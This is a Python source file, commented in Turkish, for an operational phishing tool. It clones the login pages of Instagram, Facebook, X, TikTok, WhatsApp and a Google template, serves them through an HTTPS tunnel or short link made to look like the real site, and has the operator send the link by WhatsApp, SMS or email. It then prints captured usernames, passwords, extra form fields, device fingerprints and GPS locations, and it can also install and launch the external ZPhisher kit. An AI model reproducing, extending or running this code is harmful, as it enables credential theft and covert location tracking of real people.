#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
V1.670.0 — PHISHING MODÜLÜ
Kendi gömülü form yakalayıcı (phishing.py) + isteğe bağlı harici ZPhisher.

V1.670.0: Öncelik artık gömülü sunucuda — harici kurulum gerekmez.
"""

import os
import socket
import subprocess
import time

import phishing

ZPHISHER_DIZIN = os.path.expanduser("~/zphisher")
ZPHISHER_PYTHON = "python3"
ZPHISHER_PORT = 8000
GOMULU_PORT = 8080

# (marka, yönlendirme, klonlanacak GERÇEK login URL'si)
# (marka, yönlendirme, klonlanacak GERÇEK login URL'si, link yolu)
# Link yolu: tünel adresine eklenir → link orijinal siteye benzer görünür
MARKALAR = {
    "1": ("Instagram", "https://www.instagram.com",
          "https://www.instagram.com/accounts/login/", "/accounts/login/"),
    "2": ("Facebook", "https://www.facebook.com",
          "https://m.facebook.com/login.php", "/login.php"),
    # Google: OAuth origin_mismatch veriyor → gömülü şablon (klon_url None)
    "3": ("Google", "https://accounts.google.com", None, "/signin"),
    "4": ("X (Twitter)", "https://x.com",
          "https://x.com/i/flow/login", "/i/flow/login"),
    "5": ("TikTok", "https://www.tiktok.com",
          "https://www.tiktok.com/login", "/login"),
    "6": ("WhatsApp", "https://web.whatsapp.com",
          "https://web.whatsapp.com/", "/"),
}


def _kurulum_kontrol():
    return os.path.exists(os.path.join(ZPHISHER_DIZIN, "zphisher.py"))


def _kurulum():
    from rich.console import Console
    console = Console()
    console.print("\n[bold #ff1744]🎣 ZPHISHER KURULUMU[/]")
    if _kurulum_kontrol():
        console.print(f"  [bold #00ff41]✔[/] Zaten kurulu: {ZPHISHER_DIZIN}")
        return True
    console.print("  [bold #ffe600]⏳[/] İndiriliyor...")
    try:
        p = subprocess.run(
            ["git", "clone", "--depth", "1",
             "https://github.com/ZerBeas/zphisher.git", ZPHISHER_DIZIN],
            capture_output=True, text=True, timeout=120,
        )
        if p.returncode != 0:
            console.print(f"  [bold #ff1744]✘[/] {p.stderr[:200]}")
            return False
    except Exception as e:
        console.print(f"  [bold #ff1744]✘[/] {e}")
        return False
    console.print("  [bold #00ff41]✔[/] İndirildi")
    return True


def _sunucu_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def _gomulu_calistir(console, marka, yonlendirme, klon_url=None, yol="/"):
    """Sunucuyu başlat (klon varsa orijinal sayfa), yakalananları canlı göster."""
    mod = "ORİJİNAL SAYFA KLONU" if klon_url else "GÖMÜLÜ"
    console.print(f"\n[bold #ff1744]🎣 {marka} — {mod}[/]")
    try:
        sunucu, _, url, klon_var = phishing.baslat(
            marka, yonlendirme, GOMULU_PORT, klon_url=klon_url)
    except OSError as e:
        console.print(f"  [bold #ff1744]✘ Sunucu başlatılamadı: {e}[/]")
        return
    # V2.100.0: port doluysa başlat() boş port seçer — tünel GERÇEK porta bağlanmalı
    gercek_port = sunucu.server_address[1]
    if gercek_port != GOMULU_PORT:
        console.print(f"  [bold #ffe600]⚠ Port {GOMULU_PORT} doluydu → {gercek_port} kullanılıyor[/]")
    if klon_url and not klon_var:
        console.print("  [bold #ffe600]⚠ Klon alınamadı — gömülü şablon kullanılıyor[/]")

    # Link biçimi seçimi
    console.print(f"\n  [bold #ffe600]Link biçimi:[/]")
    console.print(f"    [bold #ff1744][1][/]  🌐 HTTPS tünel (cloudflared — gerçek https link)")
    console.print(f"    [bold #ff1744][2][/]  🔗 Kısa link (tinyurl)")
    console.print(f"    [bold #ff1744][3][/]  🏠 Yerel IP ({url})")
    secim = console.input("  → ").strip() or "1"

    paylas = url
    tunel_proc = None
    if secim == "1":
        console.print("  [bold #ffe600]⏳ Tünel açılıyor (DNS yayılımı bekleniyor)...[/]")
        sonuc = phishing.tunel_baslat(gercek_port)
        if sonuc:
            taban, tunel_proc = sonuc
            # Yolu ekle → link orijinal siteye benzer görünür
            paylas = taban.rstrip("/") + yol
            console.print("  [bold #00ff41]✔ HTTPS tünel hazır ve doğrulandı[/]")
        else:
            console.print("  [bold #ff1744]✘ Tünel açılamadı (cloudflared yok/başarısız)[/]")
            paylas = url
    elif secim == "2":
        console.print("  [bold #ffe600]⏳ Kısa link üretiliyor (tünel + doğrulama)...[/]")
        sonuc = phishing.tunel_baslat(gercek_port)
        if sonuc:
            taban, tunel_proc = sonuc
            paylas = phishing.kisalt(taban.rstrip("/") + yol)
        else:
            paylas = phishing.kisalt(url)

    console.print(f"\n  [bold #00e5ff]📎 GÖNDERİLECEK LİNK:[/] [bold]{paylas}[/]")
    if not paylas.startswith("https://"):
        console.print("  [bold #ffe600]⚠ HTTP link — tarayıcı KONUM vermez. "
                      "Konum için [1] HTTPS tünel seç.[/]")
    console.print("  Linki WhatsApp/SMS/E-posta ile gönder. Ctrl+C ile durdur.\n")
    phishing.Yakalayici.yakalanan.clear()
    phishing.Yakalayici.ziyaretler.clear()
    phishing.Yakalayici.cihazlar.clear()
    try:
        while True:
            if phishing.Yakalayici.olay.wait(timeout=1):
                phishing.Yakalayici.olay.clear()
                for z in list(phishing.Yakalayici.ziyaretler):
                    console.print(f"  [dim]👁  ZİYARET {z['zaman']} {z['ip']}[/]")
                phishing.Yakalayici.ziyaretler.clear()
                for c in list(phishing.Yakalayici.cihazlar):
                    konum = c.get("konum")
                    satir = (f"  [bold #00e5ff]📱 CİHAZ[/] {c['ip']} | "
                             f"{c.get('ekran','?')} | {c.get('tz','?')} | "
                             f"{c.get('platform','?')}")
                    if c.get("gpu"):
                        satir += f" | {c['gpu'][:28]}"
                    if konum:
                        satir += (f" | [bold #00ff41]📍 {konum.get('lat')},"
                                  f"{konum.get('lon')} (±{konum.get('hassas','?')}m)[/]")
                    elif c.get("konum_hata"):
                        satir += f" | [yellow]📍 yok: {c['konum_hata'][:30]}[/]"
                    console.print(satir)
                    # V1.800.0: Cihazın gönderdiği TÜM teknik alanlar
                    ekstra = {a: d for a, d in c.items()
                              if a not in ("ip", "tip", "zaman", "ekran", "tz",
                                           "platform", "gpu", "konum", "konum_hata",
                                           "pencere", "ua")
                              and d not in ("", None, False)}
                    if ekstra:
                        for a, d in list(ekstra.items())[:12]:
                            console.print(f"      [dim]• {a} = {str(d)[:70]}[/]")
                    if c.get("pencere"):
                        console.print(f"      [dim]• pencere = {c['pencere']}[/]")
                phishing.Yakalayici.cihazlar.clear()
                for k in list(phishing.Yakalayici.yakalanan):
                    console.print(
                        f"  [bold #00ff41]✔ KİMLİK YAKALANDI[/] {k['zaman']} "
                        f"[dim]{k['ip']}[/] → [bold]{k['kullanici']}[/] / [bold]{k['sifre']}[/]"
                    )
                    # V1.800.0: Sadece kullanıcı/şifre değil — TÜM alanlar
                    ekstra = {a: d for a, d in (k.get("alanlar") or {}).items()
                              if a not in ("kullanici", "sifre")
                              and d not in ("", None)}
                    if ekstra:
                        console.print(f"    [dim]diğer alanlar ({len(ekstra)}):[/]")
                        for a, d in list(ekstra.items())[:15]:
                            deger = str(d)
                            if len(deger) > 70:
                                deger = deger[:70] + "…"
                            console.print(f"      [dim]• {a} = {deger}[/]")
                    if k.get("alan_sayisi", 0) > 15:
                        console.print(f"      [dim]… +{k['alan_sayisi'] - 15} alan daha "
                                      f"(credentials.jsonl)[/]")
                phishing.Yakalayici.yakalanan.clear()
    except KeyboardInterrupt:
        console.print("\n  [bold #ffe600]⏹ Sunucu durduruldu.[/]")
    finally:
        phishing.durdur(sunucu)
        if tunel_proc:
            try:
                tunel_proc.terminate()
            except Exception:
                pass


def _harici_calistir(profil, console):
    if not _kurulum_kontrol() and not _kurulum():
        return None
    ip = _sunucu_ip()
    link = f"http://{ip}:{ZPHISHER_PORT}"
    console.print(f"\n[bold #ff1744]🎣 ZPHISHER — {profil}[/]")
    console.print(f"  Link: [bold #00e5ff]{link}[/]  (Ctrl+C ile durdur)\n")
    cmd = [ZPHISHER_PYTHON, os.path.join(ZPHISHER_DIZIN, "zphisher.py"),
           "-p", profil, "-i", "0", "-P", str(ZPHISHER_PORT)]
    try:
        proc = subprocess.Popen(cmd, cwd=ZPHISHER_DIZIN,
                                stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
        time.sleep(3)
        if proc.poll() is not None:
            console.print(f"  [bold #ffe600]⚠[/] {(proc.stdout.read() if proc.stdout else '')[:300]}")
        else:
            console.print(f"  [bold #00ff41]✔ Çalışıyor (PID {proc.pid})[/]")
            return proc
    except Exception as e:
        console.print(f"  [bold #ff1744]✘ {e}[/]")
    return None


def ekran_zphisher():
    from rich.console import Console
    from rich.panel import Panel
    from rich import box

    console = Console()
    BASLIK = "bold #ff1744"
    CERCEVE = "bold #ff1744"

    while True:
        console.clear()
        marka_satirlari = "\n".join(
            f"  [bold #ff1744][{k}][/]  {v[0]}" for k, v in MARKALAR.items()
        )
        metin = (
            f"[{BASLIK}]🎣 PHISHING (V1.670.0)[/{BASLIK}]\n\n"
            f"  Orijinal site klonu — gerçek login sayfası, bilgiler bize gelir\n\n"
            f"{marka_satirlari}\n"
            f"  [bold #ff1744][7][/]  🔧 Harici ZPhisher (zero-click)\n"
            f"  [bold #ff1744][8][/]  🌐 Özel URL klonla\n"
            f"  [bold #ffe600][0][/]  GERİ\n"
        )
        console.print(Panel(metin, title="PHISHING — FORM YAKALAMA",
                            box=box.DOUBLE, border_style=CERCEVE, padding=(1, 2)))
        secim = console.input("\n[bold #ff1744]→[/] Seçim: ").strip()
        if secim == "0":
            return
        if secim in MARKALAR:
            marka, yonlendirme, klon_url, yol = MARKALAR[secim]
            _gomulu_calistir(console, marka, yonlendirme, klon_url, yol)
            console.input("\n[bold #ffe600]Menüye dönmek için Enter...[/]")
        elif secim == "8":
            url = console.input("Klonlanacak login URL: ").strip()
            if url:
                _gomulu_calistir(console, "Giriş", url, url)
                console.input("\n[bold #ffe600]Enter...[/]")
        elif secim == "7":
            profil = console.input("Profil (ios/android): ").strip() or "ios"
            _harici_calistir(profil, console)
            console.input("\n[bold #ffe600]Enter...[/]")


if __name__ == "__main__":
    ekran_zphisher()
